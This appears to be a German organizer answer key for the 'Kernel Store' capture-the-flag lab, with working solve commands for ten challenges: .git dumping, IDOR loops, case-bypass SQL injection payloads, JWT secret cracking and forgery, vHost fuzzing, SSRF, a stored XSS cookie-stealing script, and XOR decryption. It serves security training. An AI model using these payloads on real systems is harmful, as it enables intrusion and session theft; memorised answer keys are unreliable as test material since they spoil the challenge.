# Kernel Store CTF — Musterlösung

Interne Lösungshinweise für die Organisatoren. **Nicht an Teilnehmer geben.**
Flag-Format: `KS{uuid4}`. Shop lokal unter `http://localhost:8080`, Admin-vHost
`admin.kernelstore.de` (per Host-Header oder `/etc/hosts`).

Automatischer Regressionstest aller Web-Challenges: `./solves/run_all.sh`.
c10 separat: `python3 solves/verify_c10_pcap.py`.

Alle Befehle sind für **bash**. Platzhalter wie `HIER_AUS_C03` oder `<…>` durch den
echten Wert ersetzen. Für den Admin-vHost am bequemsten `127.0.0.1 admin.kernelstore.de`
in `/etc/hosts` eintragen (oder den `Host:`-Header wie unten mitgeben).

---

## Kapitel 1 — Recon

### c01 · Verstecktes Impressum (leicht)
1. `robots.txt` abrufen: `curl http://localhost:8080/robots.txt` → `Disallow: /backup/`.
2. `/backup/` öffnen — das Verzeichnis-Listing zeigt `impressum_2024_alt.html`.
3. Die Seite enthält im HTML-Kommentar die Flag und die Adresse `ops@kernelstore.de`.

```
curl -s http://localhost:8080/backup/impressum_2024_alt.html | grep KS
```

### c03 · Vergessene Versionsgeschichte (mittel)
1. `/.git/` ist erreichbar (ohne Listing, aber Einzeldateien laden): `curl http://localhost:8080/.git/HEAD`.
2. Repo dumpen: `git-dumper http://localhost:8080/.git/ dump` (oder GitTools).
3. `git log` zeigt vier Commits. Im Commit **„Admin-Panel Login + Config“** liegt in `config.py`:
   - `DEPLOY_TOKEN` = **Flag c03**
   - `ADMIN_USER` / `ADMIN_PASSWORD` (für c04 nötig)

```
git-dumper http://localhost:8080/.git/ dump && cd dump && git log -p | grep -E "KS\{|ADMIN_"
```

---

## Kapitel 2 — Initial Access

### c02 · Fremde Bestellungen (leicht, IDOR)
1. Kundenkonto anlegen, man sieht die eigene Bestellung unter `/order?id=<n>`.
2. Es wird nicht geprüft, wem die Bestellung gehört → IDs durchprobieren.
3. Bestellungen ab `1001`. Eine interne Betreiber-Bestellung (Notiz „Rückerstattungen NICHT auslösen“) enthält die Flag.

`/order` verlangt eine Anmeldung, also erst registrieren (das loggt direkt ein und
füllt den Cookie-Jar `c`), dann die IDs durchprobieren:

```bash
curl -s -c c --data "name=t&email=test$RANDOM@mail.test&password=solver123" http://localhost:8080/register >/dev/null
for i in $(seq 1001 1080); do
  curl -s -b c "http://localhost:8080/order?id=$i" | grep -o 'KS{[^}]*}' && echo "  ^ Bestellung $i"
done
```

### c05 · Durchsuchbar (mittel, SQL-Injection)
1. Die Produktsuche ist SQL-injizierbar, blockt aber `union`/`select` in **Kleinschreibung**.
2. SQLite-Keywords sind case-insensitiv → `UnIoN SeLeCt` umgeht den Filter.
3. Versteckte Tabelle über `sqlite_master` finden: `ks_internal(note)`.
4. Spalten passend zu `products` (4 Stück), Flag in Spalte 2:

```
/search?q=zzz%' UnIoN SeLeCt 1, name, 1, 1 FROM sqlite_master WHERE type='table'-- -
/search?q=zzz%' UnIoN SeLeCt 1, note, 1, 1 FROM ks_internal-- -
```

### c06 · Wer darf hier rein? (mittel, JWT)
Kern: Der Server signiert mit dem schwachen Secret `letmein`, prüft aber nur `HS256`.
`alg:none` scheitert daher, das Knacken des Secrets dagegen nicht. Mit dem Secret
stellt man sich beliebige Claims (hier `role: staff`) selbst aus.

**1. Als Kunde einloggen und ein echtes Token holen.**
```bash
curl -s -c c --data "name=t&email=jwt$RANDOM@mail.test&password=solver123" http://localhost:8080/register >/dev/null
curl -s -b c http://localhost:8080/api/token
```
Antwort: `{"token":"eyJhbGciOiJIUzI1NiJ..."}`. Payload ansehen (zeigt `"role":"customer"`):
```bash
TOKEN=eyJ...
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null; echo
```

**2. Secret per Wordlist knacken** (Modus 16500 = JWT):
```bash
echo "$TOKEN" > jwt.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
# Ergebnis danach: hashcat -m 16500 jwt.txt --show   -> letmein
```
Alternativ: `jwt_tool "$TOKEN" -C -d /usr/share/wordlists/rockyou.txt`.

**3. Token mit `role: staff` fälschen und mit dem Secret signieren:**
```bash
FORGED=$(python3 -c 'import jwt; print(jwt.encode({"uid":1,"name":"ops","role":"staff"},"letmein",algorithm="HS256"))')
```

**4. Gefälschtes Token an den Staff-Endpoint schicken:**
```bash
curl -s http://localhost:8080/api/staff/summary -H "Authorization: Bearer $FORGED"
```
→ `{"flag":"KS{…}"}`.

---

## Kapitel 3 — Admin-Bereich

### c04 · Die Hintertür (mittel, vHost + Credential-Reuse)
Das Admin-Panel läuft nicht unter `/admin`, sondern auf einem eigenen vHost. Ohne DNS
findet man ihn per Host-Header-Fuzzing: alle „normalen“ Antworten wegfiltern, die
abweichende bleibt übrig.

```bash
# kleine Subdomain-Liste (im echten Durchlauf eine aus SecLists ziehen)
printf 'www\ndev\nstaging\nshop\napi\nadmin\nintern\nbackend\n' > subs.txt

# Baseline = Antwortgröße eines Fantasie-Hosts
BASE=$(curl -s -H "Host: nichtda.kernelstore.de" http://localhost:8080/ | wc -c)

# Fuzzing: -fs filtert die Baseline-Größe raus -> admin bleibt übrig
ffuf -u http://localhost:8080/ -H "Host: FUZZ.kernelstore.de" -w subs.txt -fs "$BASE"
```

Gefundenen vHost bestätigen und mit den Credentials aus **c03** einloggen
(`ops` + Passwort aus dem Git-Commit). Die Flag steht danach im Dashboard
(„Betreiber-Referenz“).

```bash
curl -s -H "Host: admin.kernelstore.de" \
     --data "username=ops&password=HIER_AUS_C03" \
     --cookie-jar a http://localhost:8080/login
curl -s -H "Host: admin.kernelstore.de" --cookie a http://localhost:8080/ | grep -o 'KS{[^}]*}'
```

### c07 · Hereinspaziert (mittel–schwer, SSRF)
1. Im Admin-Dashboard gibt es „Produktbild per URL importieren“ und ein Widget **„Interne Dienste“** mit `abrechnung-intern:9000`.
2. Dieser Dienst ist vom Browser aus nicht erreichbar (eigenes internes Netz, kein Port). Nur der Shop kommt dran.
3. Über die Import-Funktion den internen Dienst abrufen (Loopback ist gesperrt, interne Hosts nicht). Den Hostnamen `abrechnung-intern` löst nicht dein Rechner auf, sondern der Shop-Container, der die Anfrage stellt — genau das ist der SSRF-Kern.

```bash
# Admin-Login (Passwort aus c03), Cookie speichern
curl -s -H "Host: admin.kernelstore.de" \
     --data "username=ops&password=HIER_AUS_C03" \
     --cookie-jar a http://localhost:8080/login >/dev/null

# SSRF über die Import-Funktion auf den internen Dienst
curl -s -H "Host: admin.kernelstore.de" --cookie a \
     --data-urlencode "url=http://abrechnung-intern:9000/internal/payouts" \
     http://localhost:8080/import | grep -o 'KS{[^}]*}'
```
→ Flag im Feld `audit_ref`. Im Browser: im Dashboard die URL ins Importfeld einfügen und absenden, die Antwort darunter enthält das JSON.

### c08 · Der Admin liest mit (schwer, Stored XSS)
1. Auf `/reviews` (Kundenstimmen) werden Bewertungen ungefiltert gerendert → Stored XSS.
2. Ein Moderator-Bot besucht die Seite alle ~15 s mit einem Cookie `moderator_session` (= Flag, nicht HttpOnly).
3. Payload als Bewertung posten, der das Cookie an den Exfil-Eingang schickt:

```html
<script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script>
```
4. Kurz warten, dann unter `/loot` die gestohlenen Cookies ablesen → Flag.

---

## Kapitel 4 — Beweise sichern

### c09 · Verschlüsselte Buchhaltung (mittel, Crypto)
Der Export ist Base64 über einem Repeating-Key-XOR. Der Klartext ist JSON und beginnt
immer gleich mit `{"hinweis": "Interner Zahlungsexport"`. Dieser bekannte Anfang
(Known-Plaintext) liefert den Schlüssel: `Geheimtext XOR bekannter Anfang = Schlüssel`.
Weil der Schlüssel (16 Byte) sich wiederholt, reicht der Anfang für den ganzen Schlüssel.

**1. Admin-Login (Passwort aus c03) und Export herunterladen:**
```bash
curl -s -H "Host: admin.kernelstore.de" \
     --data "username=ops&password=HIER_AUS_C03" \
     --cookie-jar a http://localhost:8080/login >/dev/null
curl -s -H "Host: admin.kernelstore.de" --cookie a \
     http://localhost:8080/export -o zahlungen_export.b64
```

**2. Dekodieren, Schlüssel ableiten, entschlüsseln, Flag ablesen:**
```bash
python3 - <<'PY'
import base64, re
ct = base64.b64decode(open("zahlungen_export.b64", "rb").read())   # Base64 -> Geheimtext
known = b'{"hinweis": "Interner Zahlungsexport"'                    # bekannter Klartext-Anfang
ks = bytes(c ^ p for c, p in zip(ct, known))                        # -> Schlüsselstrom
klen = next(k for k in range(1, len(ks) + 1)                        # kürzeste Periode = Schlüssellänge (16)
            if all(ks[i] == ks[i % k] for i in range(len(ks))))
key = ks[:klen]
pt = bytes(ct[i] ^ key[i % klen] for i in range(len(ct)))           # alles entschlüsseln
print(pt.decode())
print("FLAG:", re.search(r"KS\{[^}]*\}", pt.decode()).group())
PY
```

Alternativ ohne Code mit CyberChef: Export einfügen → „From Base64“ → „XOR“ mit dem
in Schritt 2 ermittelten Schlüssel. Flag steht im Feld `audit_ref`.

### c10 · Follow the money (mittel, Forensik)
1. Die PCAP hängt als Datei an der CTFd-Challenge „Follow the money“ (Download in der Beschreibung). Herunterladen und in Wireshark öffnen.
2. Die Streams zu `203.0.113.77:8080` (Cash-out-Server) sind interessant — Rechtsklick → **Follow → HTTP Stream**.
3. Die POST-Anfrage `/api/v2/transfer` zeigt im Body die Ziel-IBAN des Geldwäsche-Kontos und im Header `X-Audit-Token` einen Base64-Wert.
4. `X-Audit-Token` base64-dekodieren → Flag (den echten Wert aus Wireshark einsetzen):

```bash
echo 'HIER_DER_ECHTE_TOKEN' | base64 -d; echo
```

---

## Abhängigkeiten (Verkettung)

- **c03 → c04 → c07 / c09**: Der Git-Fund liefert die Admin-Credentials, der Admin-Bereich schaltet SSRF (c07), den Export (c09) und ist Voraussetzung dafür.
- **c01** nennt `ops@kernelstore.de` — derselbe Autor taucht später im Git-Verlauf (c03) auf.
- **c06** ist ein unabhängiger zweiter Weg zu erhöhten Rechten (Staff) neben dem Admin-Login.

## Empfohlene Reihenfolge / Punkte
c01 (100) · c02 (150) · c03 (200) · c04 (250) · c05 (250) · c06 (300) · c07 (350) · c08 (400) · c09 (300) · c10 (300)